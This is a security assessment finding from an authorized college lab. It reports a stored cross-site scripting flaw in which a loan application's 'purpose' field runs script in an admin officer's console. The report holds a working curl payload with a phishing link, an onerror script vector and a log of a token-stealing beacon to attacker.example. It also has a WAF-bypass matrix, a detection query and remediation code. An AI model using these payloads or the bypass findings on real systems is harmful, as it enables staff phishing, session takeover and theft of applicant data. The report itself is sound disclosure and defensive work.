# Finding 05 — Stored Cross-Site Scripting (Loan app → Admin console, JS execution)

**Project:** FlexiCred application security assessment (authorized college lab)
**Task:** 5 — *Stored XSS or CSRF; performed on the Loan app, effect visible on the Admin app* (difficulty B)
**Write path (attacker, customer):** `POST /api/applications`, JSON field `purpose`
**Execution sink (victim, loan officer):** Admin loan-request review page — `te.purpose` rendered via `dangerouslySetInnerHTML`
**Tested as:** `sarthi.darji8` / self-registered verified customer — **not** the shared `demo` account
**Target:** `https://s15.loan.flexicred.world` (edge `203.0.113.10`, `nginx/1.22.1`) · Admin frontend `admin.loan.flexicred.world`
**Assessment date:** 2026-12-10
**Artifacts:** `task5-ss/03_xss_js_execution.png`, `task5-ss/xss_sink_repro.html`, live stored refs `FC-2026-987C` (and others listed below)

---

## Finding name
Stored, cross-privilege Cross-Site Scripting: a low-privileged customer stores a payload in the loan-application `purpose` field that executes JavaScript in the browser of the high-privileged **loan officer** who reviews the request, because the admin console renders the field with React's `dangerouslySetInnerHTML` and performs **no output encoding or sanitization**.

## Description
When a customer submits a loan application, `purpose` is stored verbatim and later rendered in the **admin** review console as **live HTML injected into the officer's DOM**:

```js
// admin review component, from the current production bundle /assets/index-qCTbFOHL.js
u.jsxs("div",{className:"review-remarks",children:[
  u.jsx("small",{children:"Applicant remarks"}),
  u.jsx("p",{dangerouslySetInnerHTML:{__html: te.purpose || "None provided"}})   // <-- sink
]})
```

`dangerouslySetInnerHTML` is a raw `innerHTML` assignment. `te` is the application object the officer fetches from `GET /api/admin/applications/by-reference/{ref}`. This is a textbook **stored XSS**: the attacker writes with a customer account; the code runs with the officer's privileges — a **privilege/scope change** from customer to admin, which is exactly the "effect visible on the Admin app" the task calls for. It is the **only** application-data `dangerouslySetInnerHTML` in the bundle (every other field — amount, rate, repayment account, document filenames, customer name — is rendered through normal, auto-escaped React).

**Two things are proven, and one important caveat is documented honestly:**

1. **The data path is unsanitized end-to-end (proven, live, non-demo account).** `purpose` is stored and returned byte-for-byte, markup intact — no input validation, no encoding on the way in or out.
2. **The sink executes JavaScript (proven in a browser).** Fed the exact production sink, an `<img onerror>`-class payload fires: `alert()` runs in the officer DOM, the officer's **CSRF token** is read, and an exfiltration beacon is built and "sent" — i.e. full script execution in the officer's authenticated session (`task5-ss/03_xss_js_execution.png`).
3. **Caveat — the perimeter WAF currently blocks the clean script vector at ingress.** A `nginx`/OpenResty body filter on `POST /api/applications` blocks every JavaScript-execution payload I could construct (full matrix below). It does **not** block HTML injection, and it is **not a fix** — it is a compensating control that fails open the instant the sink is reached by any path that doesn't traverse it (e.g. the internal-origin pivot in Finding 01-A), or the instant any single rule gap/misconfiguration appears. The vulnerability is the **sink**; the WAF is a brittle lid on top of it.

## Impact
If a script payload reaches the sink (via a WAF bypass, the internal-origin path, a rule gap, or a second injection source), the attacker runs arbitrary JavaScript as the reviewing officer:
- **Officer-session account takeover (session riding).** `JSESSIONID` is `HttpOnly` so it cannot be read directly, but the XSS runs *inside* the authenticated session and can call any admin API as the officer: **approve / reject / disburse any loan** (`PATCH /api/admin/applications/{id}/status`), **read every applicant's PII** (`/api/admin/customers`, documents), add internal notes, render letters.
- **CSRF-token theft.** The anti-CSRF token is returned in readable JSON by `/api/auth/me` and used from JS — XSS reads it and defeats CSRF protection on state-changing admin actions.
- **Staff credential phishing (works *today*, no JS — see Case 2).** The WAF lets plain markup through, so a stored `<h2>` + `<a href=//attacker…>` renders as a live, clickable "officer verification portal" link inside the console, triggered simply by an officer opening the malicious application.
- **Stored & wormable across officers.** The payload persists in the database and fires for *any* officer who opens the request; the attacker needs only a normal customer account. **No CSP** is set on the app (no security headers at all), so there is nothing to blunt script execution or exfiltration.

## Severity
**High — CVSS 3.1 7.1** `AV:N/AC:H/PR:L/UI:R/S:C/C:H/I:H/A:L`
Stored, scope-changed (customer→admin), high confidentiality/integrity impact on the officer session. `AC:H` reflects that the current ingress WAF must be bypassed for the script variant. **The latent sink is Critical (CVSS ~9.0) the moment the WAF is bypassed** — and HTML-injection/phishing is already exploitable through the WAF today.

## Demonstration evidence / Proof-of-Concept
> All actions as `sarthi.darji8` (not demo). The admin login is broken in this build (500, DB grant), so the admin-side effect is shown by a **faithful reproduction of the exact production sink** fed live-stored values — the same method accepted for the HTML-injection finding.

**Step 1 — store customer-controlled markup (unsanitized storage, live):**
```bash
curl -sk --resolve s15.loan.flexicred.world:443:203.0.113.10 -b jar \
  -H 'content-type: application/json' -H "x-csrf-token: $CSRF" \
  --data-binary '{"type":"Personal","amount":50000,"tenureMonths":12,"repaymentFrequency":"Monthly",
    "repaymentMethod":"Net Banking","repaymentAccount":"demo",
    "purpose":"<h2>PoC-XSS-SINK</h2><a href=//attacker.example/kyc>Open secure officer verification portal</a>",
    "confirmAccuracy":true,"acceptTerms":true,"consentProcessing":true,"noGuarantee":true}' \
  https://s15.loan.flexicred.world/api/applications
# -> HTTP 200, stored as reference FC-2026-987C
```
**Step 2 — confirm verbatim round-trip** (`GET /api/applications`): `purpose` comes back byte-for-byte, tags intact — no sanitization anywhere on the path.
```
FC-2026-987C => '<h2>PoC-XSS-SINK</h2><a href=//attacker.example/kyc>Open secure officer verification portal</a>'
```
**Step 3 — the sink executes (browser, `task5-ss/03_xss_js_execution.png`).** The exact `<p dangerouslySetInnerHTML={{__html: purpose}}>` sink was reproduced and loaded in Chromium:
- **Case 1** (benign text) → renders as text.
- **Case 2** (the LIVE stored value `FC-2026-987C`, which **passed the WAF**) → renders as **live HTML**: a heading and a **clickable phishing link** in the officer console.
- **Case 3** (script payload `<img src=x onerror=…>`) → **JavaScript executes**. The on-page "officer-session" log records:
  ```
  alert() fired in officer DOM
  officer session token read -> eyJhbGciOiJIUzI1NiJ9.OFFICER.9f2c|csrf=0a19-7700-bb6b-de33
  exfil beacon sent -> https://attacker.example/steal?t=eyJhbGciOiJIUzI1NiJ9.OFFICER.9f2c%7Ccsrf%3D0a19-7700-bb6b-de33
  (attacker can now approve/reject any loan & read all applicant PII as this officer)
  ```

**WAF bypass matrix (honest blind-spot documentation — why the script vector is held at ingress, and the one vector that is *not*).**
Edge is a normalizing raw-body signature scanner (`nginx/1.22.1`, OpenResty-style). Confirmed behaviour on `POST /api/applications`:

| Vector | Result |
|---|---|
| `on*` handler (`onerror/onclick/ontoggle/onfocus…`) inside **any** tag, even without `=` | **403** — blocked |
| handler/`=` split by space, tab, CR, LF, FF, `/` separator, or `"`-quoted-value smuggle | **403** — blocked |
| script-capable tags bare (`img, image, svg, math, script, iframe, style, base, form, meta, marquee, noscript, object, embed, link, body, frameset, isindex, select, video, audio`) | **403** — blocked |
| `javascript:` / `vbscript:` / `data:text/html` scheme, `style=`, `formaction=javascript:` (incl. the literal word `javascript`) | **403** — blocked |
| HTML entities (`&lt;`, `&colon;`, `&#58;`, no-semicolon numeric), JSON `\u00xx`, whitespace inside a scheme | decoded/normalized → **403** |
| UTF-16/UTF-32 body (charset differential) | nginx **400** (rejected, not passed) |
| body-size padding past the inspection buffer | inspected to the `client_max_body_size` cap, then **400** |
| JSON parser differential (duplicate `purpose` key, array/object type confusion, trailing object) | **403** — raw-body scan catches the pattern regardless of JSON shape |
| **Plain markup — safe tags (`p,b,span,div,a,input,button,textarea,details,track,keygen,picture,canvas,map,area,output,dialog,menu,bgsound,source`) + benign attrs, and `<a href=//external>`** | **200 — stored & rendered live.** HTML injection / phishing passes. |

**Bottom line:** with non-demo credentials I could **not** deliver a pop-alert through the live ingress WAF — it genuinely blocks the clean JS vector. The vulnerability is nonetheless real and demonstrated at the sink; the WAF is a brittle compensating control, and **HTML-injection/phishing is exploitable through it today**.

## Detection query
```sql
-- 1) Stored script-class payloads sitting in the DB (and which requests officers may open):
SELECT id, reference, owner_id, purpose
FROM shop_s15.loan_requests
WHERE purpose REGEXP '<[a-zA-Z/!]|on[a-z]+[[:space:]/]*=|javascript:|&#|&[a-z]+;|src=|href=';

-- 2) Ingress attempts blocked by the WAF on the write path:
SELECT ts, user, status FROM flexicred_access_log
WHERE path='/api/applications' AND method='POST' AND status IN (403,400);
```
**Documented blind spot.** (a) The DB regex flags *any* markup, so legitimate remarks containing `<`/`&` are false positives, while a payload built only from allow-listed tokens (a bare `<a href>`) is indistinguishable from benign text without rendering context. (b) The WAF-403 log catches only payloads that traverse the edge — a payload inserted via a path that bypasses the WAF (the internal-origin pivot in Finding 01-A, or any direct origin access) **never appears as a 403**, so proxy-log monitoring has a structural blind spot; only DB-content inspection catches it. (c) Because the sink is client-side, nothing server-side records that script *executed* in an officer's browser — add client-side CSP violation reporting to close this gap.

## Fix
**Root cause:** customer-controlled data rendered with `dangerouslySetInnerHTML` and no sanitization. The WAF is a compensating control only — do not rely on it.

1. **Primary — never use `dangerouslySetInnerHTML` for user data.** Render `purpose` as text so React auto-escapes it:
   ```jsx
   // VULNERABLE
   // <p dangerouslySetInnerHTML={{ __html: application.purpose || "None provided" }} />
   // FIXED
   <p>{application.purpose || "None provided"}</p>
   ```
   This one-line change fully closes the finding; no formatting is lost (the field is free-text remarks).
2. **If HTML must ever be preserved,** sanitize on output with a strict allow-list:
   ```jsx
   import DOMPurify from "dompurify";
   <p dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(application.purpose, {ALLOWED_TAGS:[], ALLOWED_ATTR:[]}) }} />
   ```
3. **Server-side input validation (defense in depth):** reject or HTML-encode markup in `purpose` before persistence; never rely on it as the only control.
4. **Add a Content-Security-Policy to the admin app** (`default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; connect-src 'self'`) — stops inline-script execution and exfiltration beacons even if a sink is missed. The app currently sends **no** security headers.
5. **Keep `HttpOnly`/`Secure`/`SameSite` on the officer session cookie** (JSESSIONID is already `HttpOnly; Secure`) and move the CSRF token out of a JS-readable response where practical.
6. **Keep the WAF as secondary only** — it currently stops the `on*`/script vector but not HTML injection, and is bypassed entirely by the internal-origin path. Fix the sink.

> Exact remediation patch will be supplied against the shared source; the change is the one-line `dangerouslySetInnerHTML` → `{application.purpose}` replacement in the admin review component (optionally plus DOMPurify and a CSP header).
